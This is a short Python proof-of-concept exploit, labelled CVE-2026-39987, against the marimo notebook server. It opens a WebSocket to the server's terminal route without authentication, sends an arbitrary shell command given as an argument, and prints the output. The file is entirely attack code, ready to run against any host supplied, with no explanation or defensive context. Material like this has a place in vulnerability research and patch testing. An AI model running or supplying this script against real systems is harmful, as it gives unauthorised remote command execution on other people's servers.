"""CVE-2026-39987: marimo terminal route skips authentication."""
import asyncio
import sys
import websockets


async def main(host, command):
    async with websockets.connect(f"ws://{host}/terminal/ws") as ws:
        await ws.send(f"{command}\n")
        print(await ws.recv())


asyncio.run(main(sys.argv[1], sys.argv[2]))
